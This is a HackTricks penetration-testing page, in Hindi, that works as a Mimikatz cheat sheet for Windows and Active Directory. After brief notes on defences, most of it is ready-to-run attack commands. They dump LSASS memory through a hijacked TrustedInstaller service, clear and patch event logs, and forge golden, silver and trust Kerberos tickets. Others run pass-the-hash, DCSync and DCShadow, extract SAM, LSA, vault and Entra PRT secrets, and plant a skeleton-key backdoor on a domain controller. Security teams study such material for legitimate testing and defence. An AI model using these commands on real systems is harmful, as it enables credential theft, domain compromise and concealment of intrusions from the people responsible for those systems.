# Mimikatz

{{#include ../../banners/hacktricks-training.md}}


**यह पेज [adsecurity.org](https://adsecurity.org/?page_id=1821) के एक पेज पर आधारित है**। अधिक जानकारी के लिए मूल पेज देखें!<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="lm-and-clear-text-in-memory"></span>मेमोरी में LM और स्पष्ट-पाठ

Windows 8.1 और Windows Server 2012 R2 से आगे, क्रेडेंशियल चोरी से बचाव के लिए महत्वपूर्ण उपाय लागू किए गए हैं:

- सुरक्षा बढ़ाने के लिए **LM हैश और सादे-पाठ वाले पासवर्ड** अब मेमोरी में संग्रहीत नहीं किए जाते। Digest Authentication को अक्षम करने के लिए, एक विशिष्ट रजिस्ट्री सेटिंग _HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest "UseLogonCredential"_ को DWORD मान `0` पर कॉन्फ़िगर करना आवश्यक है, ताकि LSASS में "स्पष्ट-पाठ" वाले पासवर्ड कैश न हों।

- **LSA Protection** को Local Security Authority (LSA) प्रक्रिया को अनधिकृत मेमोरी रीडिंग और कोड इंजेक्शन से बचाने के लिए पेश किया गया है। यह LSASS को एक संरक्षित प्रक्रिया के रूप में चिह्नित करके किया जाता है। LSA Protection को सक्रिय करने के लिए:
  1. _HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Lsa_ पर रजिस्ट्री में बदलाव करके `RunAsPPL` को `dword:00000001` पर सेट करें।
  2. प्रबंधित उपकरणों पर यह रजिस्ट्री परिवर्तन लागू करने वाला Group Policy Object (GPO) लागू करें।

इन सुरक्षा उपायों के बावजूद, Mimikatz जैसे टूल विशिष्ट ड्राइवरों का उपयोग करके LSA Protection को दरकिनार कर सकते हैं, हालांकि ऐसी गतिविधियां इवेंट लॉग में दर्ज होने की संभावना है।

आधुनिक वर्कस्टेशन पर यह और भी महत्वपूर्ण है, क्योंकि **Windows 11 22H2+ और Windows Server 2025 के डोमेन से जुड़े, गैर-DC सिस्टम पर Credential Guard डिफ़ॉल्ट रूप से सक्षम होता है**, जबकि **नए Windows 11 22H2+ इंस्टॉल पर LSASS-as-PPL डिफ़ॉल्ट रूप से सक्षम होता है**। व्यवहार में, इसका अर्थ है कि `sekurlsa::logonpasswords` से अक्सर पुराने तरीकों की अपेक्षा कम जानकारी मिलती है और ऑपरेटर तेजी से **ऑफ़लाइन मिनीडंप**, **Kerberos कुंजी निष्कर्षण (`sekurlsa::ekeys`)**, या **CloudAP/PRT-केंद्रित मॉड्यूल** की ओर रुख करते हैं। सुरक्षा के लिए, [Windows क्रेडेंशियल सुरक्षा](credentials-protections.md) देखें।

### <span class="translation-source-anchor" id="counteracting-sedebugprivilege-removal"></span>SeDebugPrivilege हटाए जाने का प्रतिकार

आमतौर पर व्यवस्थापकों के पास SeDebugPrivilege होता है, जिससे वे प्रोग्रामों को डिबग कर सकते हैं। अनधिकृत मेमोरी डंप रोकने के लिए इस विशेषाधिकार को प्रतिबंधित किया जा सकता है; हमलावर मेमोरी से क्रेडेंशियल निकालने के लिए अक्सर इस तकनीक का उपयोग करते हैं। हालांकि, यह विशेषाधिकार हटा दिए जाने पर भी, TrustedInstaller खाता अनुकूलित सेवा कॉन्फ़िगरेशन का उपयोग करके मेमोरी डंप कर सकता है:

```bash
sc config TrustedInstaller binPath= "C:\\Users\\Public\\procdump64.exe -accepteula -ma lsass.exe C:\\Users\\Public\\lsass.dmp"
sc start TrustedInstaller
```

इससे `lsass.exe` की मेमोरी को फ़ाइल में डंप किया जा सकता है, जिसका बाद में किसी अन्य सिस्टम पर विश्लेषण करके क्रेडेंशियल निकाले जा सकते हैं:

```
# privilege::debug
# sekurlsa::minidump lsass.dmp
# sekurlsa::logonpasswords
```

## <span class="translation-source-anchor" id="mimikatz-options"></span>Mimikatz विकल्प

Mimikatz में इवेंट लॉग के साथ छेड़छाड़ के दो मुख्य तरीके हैं: इवेंट लॉग साफ़ करना और नई घटनाओं की लॉगिंग रोकने के लिए Event सेवा को पैच करना। इन कार्यों के लिए कमांड नीचे दिए गए हैं:

#### <span class="translation-source-anchor" id="clearing-event-logs"></span>इवेंट लॉग साफ़ करना

Mimikatz में `event::clear` कमांड उपलब्ध है। यह चुने गए क्लासिक लॉग के लिए Windows इवेंट-लॉग साफ़ करने वाला API कॉल करता है। डिफ़ॉल्ट रूप से `Security` चुना जाता है; `/log:` किसी अन्य लॉग को चुनता है, और इसे साफ़ करने के लिए कॉलर के पास आवश्यक अधिकार होने चाहिए। यह `event::drop` जैसा नहीं है, जो नए रिकॉर्ड लिखे जाने से रोकने की कोशिश करता है।<sup>[[4]](#references)</sup>

```bash
mimikatz "event::clear /log:Security" exit
```

#### <span class="translation-source-anchor" id="experimental-feature-patching-the-event-service"></span>प्रायोगिक सुविधा: Event Service में पैच लगाना

- **कमांड**: `event::drop`
- यह प्रायोगिक कमांड Event Logging Service के व्यवहार में बदलाव करने के लिए बनाई गई है, जिससे यह प्रभावी रूप से नए इवेंट रिकॉर्ड नहीं कर पाती।
- उदाहरण: `mimikatz "privilege::debug" "event::drop" exit`

- `privilege::debug` कमांड यह सुनिश्चित करती है कि Mimikatz को सिस्टम सेवाओं में बदलाव करने के लिए आवश्यक विशेषाधिकार प्राप्त हों।
- इसके बाद `event::drop` कमांड Event Logging service में पैच लगाती है।

### <span class="translation-source-anchor" id="kerberos-ticket-attacks"></span>Kerberos टिकट हमले

सिंटैक्स की त्वरित याद दिलाने के लिए नीचे दिए गए कमांड इस्तेमाल करें। [गोल्डन टिकट](../active-directory-methodology/golden-ticket.md), [सिल्वर टिकट](../active-directory-methodology/silver-ticket.md), [डायमंड टिकट](../active-directory-methodology/diamond-ticket.md) और [ओवर-पास-द-हैश / पास-द-की](../active-directory-methodology/over-pass-the-hash-pass-the-key.md) के लिए समर्पित पृष्ठों में AES/PAC/opsec की नवीनतम बारीकियाँ दी गई हैं।

### <span class="translation-source-anchor" id="golden-ticket-creation"></span>गोल्डन टिकट बनाना

गोल्डन टिकट पूरे डोमेन में किसी और की पहचान अपनाकर पहुँच प्रदान करता है। मुख्य कमांड और पैरामीटर:

- कमांड: `kerberos::golden`
- Parameters:
  - `/domain`: डोमेन का नाम।
  - `/sid`: डोमेन का सुरक्षा पहचानकर्ता (SID)।
  - `/user`: वह उपयोगकर्ता नाम जिसकी पहचान अपनानी है।
  - `/krbtgt`: डोमेन के KDC सेवा खाते का NTLM हैश।
  - `/ptt`: टिकट को सीधे मेमोरी में इंजेक्ट करता है।
  - `/ticket`: टिकट को बाद में उपयोग के लिए सहेजता है।

Example:

```bash
mimikatz "kerberos::golden /user:admin /domain:example.com /sid:S-1-5-21-123456789-123456789-123456789 /krbtgt:ntlmhash /ptt" exit
```

### <span class="translation-source-anchor" id="silver-ticket-creation"></span>सिल्वर टिकट बनाना

सिल्वर टिकट विशिष्ट सेवाओं तक पहुँच प्रदान करते हैं। मुख्य कमांड और पैरामीटर:

- कमांड: गोल्डन टिकट के समान, लेकिन विशिष्ट सेवाओं को लक्षित करता है।
- Parameters:
  - `/service`: लक्षित सेवा (जैसे, cifs, http)।
  - अन्य पैरामीटर गोल्डन टिकट के समान हैं।

Example:

```bash
mimikatz "kerberos::golden /user:user /domain:example.com /sid:S-1-5-21-123456789-123456789-123456789 /target:service.example.com /service:cifs /rc4:ntlmhash /ptt" exit
```

### <span class="translation-source-anchor" id="trust-ticket-creation"></span>ट्रस्ट टिकट बनाना

ट्रस्ट टिकट का उपयोग ट्रस्ट संबंधों का लाभ उठाकर डोमेन के बीच संसाधनों तक पहुँचने के लिए किया जाता है। मुख्य कमांड और पैरामीटर:

- कमांड: गोल्डन टिकट जैसा, लेकिन ट्रस्ट संबंधों के लिए।
- Parameters:
  - `/target`: लक्ष्य डोमेन का FQDN।
  - `/rc4`: ट्रस्ट खाते का NTLM हैश।

Example:

```bash
mimikatz "kerberos::golden /domain:child.example.com /sid:S-1-5-21-123456789-123456789-123456789 /sids:S-1-5-21-987654321-987654321-987654321-519 /rc4:ntlmhash /user:admin /service:krbtgt /target:parent.example.com /ptt" exit
```

### <span class="translation-source-anchor" id="additional-kerberos-commands"></span>अतिरिक्त Kerberos कमांड

- **टिकट सूचीबद्ध करना**:

  - कमांड: `kerberos::list`
  - वर्तमान उपयोगकर्ता सत्र के सभी Kerberos टिकट सूचीबद्ध करता है।

- **कैश पास करना**: `kerberos::ptc` MIT/Heimdal की `.ccache` फ़ाइल पढ़ता है, **न कि** `.kirbi` फ़ाइल। फ़ाइल पथ को पोज़िशनल आर्ग्युमेंट के रूप में दें: `mimikatz "kerberos::ptc C:\Temp\user.ccache" exit`।<sup>[[5]](#references)</sup>

- **टिकट पास करना**: `kerberos::ptt` `.kirbi` फ़ाइल या ऐसी फ़ाइलों वाली डायरेक्टरी पढ़ता है। यह पोज़िशनल पथ भी स्वीकार करता है, `/ticket:` नहीं: `mimikatz "kerberos::ptt C:\Temp\ticket.kirbi" exit`। व्यापक कार्यप्रवाह के लिए [टिकट पास करना](../active-directory-methodology/pass-the-ticket.md) देखें।<sup>[[6]](#references)</sup>

- **टिकट मिटाना**:
  - कमांड: `kerberos::purge`
  - सत्र से सभी Kerberos टिकट मिटाता है।
  - टिकट में हेरफेर करने वाले कमांड इस्तेमाल करने से पहले टकराव से बचने के लिए उपयोगी।

### <span class="translation-source-anchor" id="over-pass-the-hash--pass-the-key"></span>ओवर-पास-द-हैश / पास-द-की

अगर `RC4` अक्षम है या भरोसेमंद नहीं है, तो Mimikatz केवल NT हैश इस्तेमाल करने के बजाय **AES128/AES256 Kerberos कुंजियों** को मौजूदा लॉगऑन सत्र में पैच कर सकता है। आधुनिक डोमेन में यह आमतौर पर `sekurlsa::pth` को केवल NTLM तक सीमित मानने से बेहतर विकल्प है।<sup>[[1]](#references)</sup>

```bash
mimikatz "privilege::debug" "sekurlsa::ekeys" exit
mimikatz "sekurlsa::pth /user:svc_sql /domain:corp.local /aes256:<AES256_HEX> /run:powershell.exe" exit
mimikatz "sekurlsa::pth /user:administrator /domain:corp.local /ntlm:<NT_HASH> /impersonate" exit
```

`/impersonate` नया कंसोल शुरू करने के बजाय मौजूदा प्रक्रिया का फिर से उपयोग करता है। यह तब सुविधाजनक है, जब आप उसी संदर्भ में तुरंत `lsadump::dcsync` जैसे कमांड चलाना चाहते हैं।

### <span class="translation-source-anchor" id="active-directory-tampering"></span>Active Directory में छेड़छाड़

- **DCShadow**: AD ऑब्जेक्ट में हेरफेर के लिए अस्थायी रूप से किसी मशीन को DC की तरह काम करने दें। [DCShadow](../active-directory-methodology/dcshadow.md) देखें।

  - `mimikatz "lsadump::dcshadow /object:targetObject /attribute:attributeName /value:newValue" exit`

- **DCSync**: पासवर्ड डेटा का अनुरोध करने के लिए DC की नकल करें। [DCSync](../active-directory-methodology/dcsync.md) देखें।
  - `mimikatz "lsadump::dcsync /user:targetUser /domain:targetDomain" exit`

### <span class="translation-source-anchor" id="credential-access"></span>क्रेडेंशियल तक पहुँच

- **LSADUMP::LSA**: LSA से क्रेडेंशियल निकालें।

  - `mimikatz "lsadump::lsa /inject" exit`

- **LSADUMP::NetSync**: कंप्यूटर खाते के पासवर्ड डेटा का उपयोग करके DC का प्रतिरूपण करें।

  - _मूल संदर्भ में NetSync के लिए कोई विशिष्ट कमांड नहीं दिया गया है।_

- **LSADUMP::SAM**: स्थानीय SAM डेटाबेस तक पहुँचें।

  - `mimikatz "lsadump::sam" exit`

- **LSADUMP::Secrets**: रजिस्ट्री में संग्रहीत सीक्रेट डिक्रिप्ट करें।

  - `mimikatz "lsadump::secrets" exit`

- **LSADUMP::SetNTLM**: किसी उपयोगकर्ता के लिए नया NTLM हैश सेट करें।

  - `mimikatz "lsadump::setntlm /user:targetUser /ntlm:newNtlmHash" exit`

- **LSADUMP::Trust**: ट्रस्ट प्रमाणीकरण जानकारी प्राप्त करें।
  - `mimikatz "lsadump::trust" exit`

### <span class="translation-source-anchor" id="cloud-credentials--entra-id"></span>क्लाउड क्रेडेंशियल / Entra ID

**Entra ID** या **हाइब्रिड-जॉइन** किए गए होस्ट पर, `sekurlsa::cloudap` LSASS से कैश की गई **प्राइमरी रिफ़्रेश टोकन (PRT)** सामग्री उजागर कर सकता है। इसका `ProofOfPossesionKey.KeyValue` DPAPI-संरक्षित सेशन-की ब्लॉब है, पहले से डिक्रिप्ट की गई कुंजी नहीं।<sup>[[7]](#references)[[8]](#references)</sup> `/unprotect` का उपयोग करने के लिए, `dpapi::cloudapkd` को `SYSTEM` के रूप में चलाएँ (उदाहरण के लिए, उन्नत Mimikatz सेशन से `token::elevate`), या पहले `sekurlsa::dpapi` से Mimikatz का की कैश भरें। अकेले `privilege::debug` DPAPI कॉलर कॉन्टेक्स्ट को नहीं बदलता।<sup>[[8]](#references)</sup>

```bash
mimikatz "privilege::debug" "sekurlsa::cloudap" "token::elevate" "dpapi::cloudapkd /keyvalue:<KEYVALUE> /unprotect" exit
mimikatz "dpapi::cloudapkd /context:<CONTEXT> /derivedkey:<DERIVED_KEY> /prt:<PRT>" exit
```

पहले कमांड से **मेल खाता हुआ** `Context` और `Derived Key` दूसरे में कॉपी करें; संदर्भ न दिए जाने पर Mimikatz नया संदर्भ बनाता है। TPM-संरक्षित कुंजी के मामले में भी, Mimikatz मूल डिवाइस पर TPM का उपयोग करके साइनिंग कुंजी प्राप्त कर सकता है। साफ़ कुंजी को निर्यात करना आवश्यक नहीं है, लेकिन सफलतापूर्वक प्राप्त की गई डिराइव्ड-की का परिणाम ब्राउज़र कुकी पर हस्ताक्षर कर सकता है।<sup>[[7]](#references)</sup>

केवल PRT स्ट्रिंग पर्याप्त नहीं है, क्योंकि Microsoft Entra को संबंधित सेशन कुंजी के स्वामित्व का प्रमाण चाहिए।<sup>[[9]](#references)</sup> अन्य मास्टर-की विकल्पों के लिए [DPAPI कुंजी रिकवरी](../windows-local-privilege-escalation/dpapi-extracting-passwords.md) और क्लाउड-साइड प्रक्रिया के लिए [PRT पास करना](https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/pass-the-prt.html) देखें।

### <span class="translation-source-anchor" id="miscellaneous"></span>विविध

- **MISC::Skeleton**: DC पर LSASS में बैकडोर डालें।
  - `mimikatz "privilege::debug" "misc::skeleton" exit`

### <span class="translation-source-anchor" id="privilege-escalation"></span>विशेषाधिकारों में वृद्धि

- **PRIVILEGE::Backup**: बैकअप अधिकार प्राप्त करें।

  - `mimikatz "privilege::backup" exit`

- **PRIVILEGE::Debug**: डीबग विशेषाधिकार प्राप्त करें।
  - `mimikatz "privilege::debug" exit`

### <span class="translation-source-anchor" id="credential-dumping"></span>क्रेडेंशियल डंप करना

- **SEKURLSA::LogonPasswords**: लॉग-इन उपयोगकर्ताओं के क्रेडेंशियल दिखाएँ।

  - `mimikatz "sekurlsa::logonpasswords" exit`

- **SEKURLSA::Tickets**: मेमोरी से Kerberos टिकट निकालें।
  - `mimikatz "sekurlsa::tickets /export" exit`

### <span class="translation-source-anchor" id="sid-and-token-manipulation"></span>SID और टोकन में हेरफेर

- **SID::add/modify**: SID और SIDHistory बदलें।

  - जोड़ें: `mimikatz "sid::add /user:targetUser /sid:newSid" exit`
  - संशोधित करें: _मूल संदर्भ में संशोधन के लिए कोई विशिष्ट कमांड नहीं है।_

- **TOKEN::Elevate**: टोकन का प्रतिरूपण करें।
  - `mimikatz "token::elevate /domainadmin" exit`

### <span class="translation-source-anchor" id="terminal-services"></span>टर्मिनल सेवाएँ

- **TS::MultiRDP**: कई RDP सत्रों की अनुमति दें।

  - `mimikatz "ts::multirdp" exit`

- **TS::Sessions**: TS/RDP सत्रों की सूची बनाएँ।
  - _मूल संदर्भ में TS::Sessions के लिए कोई विशिष्ट कमांड नहीं दिया गया है।_

### <span class="translation-source-anchor" id="vault"></span>वॉल्ट

- Windows Vault से पासवर्ड निकालें।
  - `mimikatz "vault::cred /patch" exit`




## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [द हैकर टूल्स – Mimikatz मॉड्यूल](https://tools.thehacker.recipes/mimikatz/modules/)
- [2] [Synacktiv – WHFB और Entra ID: अपने नए कैश फ़्लो से मिलें](https://www.synacktiv.com/en/publications/whfb-and-entra-id-say-hello-to-your-new-cache-flow)
- [3] [Mimikatz कमांड संदर्भ](https://adsecurity.org/?page_id=1821)
- [4] [Mimikatz इवेंट मॉड्यूल स्रोत](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/kuhl_m_event.c)
- [5] [Mimikatz ccache मॉड्यूल स्रोत](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/kerberos/kuhl_m_kerberos_ccache.c)
- [6] [Mimikatz Kerberos मॉड्यूल स्रोत](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/kerberos/kuhl_m_kerberos.c)
- [7] [Mimikatz CloudAP DPAPI कार्यान्वयन](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/dpapi/packages/kuhl_m_dpapi_cloudap.c)
- [8] [Primary Refresh Token की और गहराई से पड़ताल](https://dirkjanm.io/digging-further-into-the-primary-refresh-token/)
- [9] [Microsoft Entra Primary Refresh Token सुरक्षा](https://learn.microsoft.com/en-us/entra/identity/devices/concept-primary-refresh-token)
{{#include ../../banners/hacktricks-training.md}}
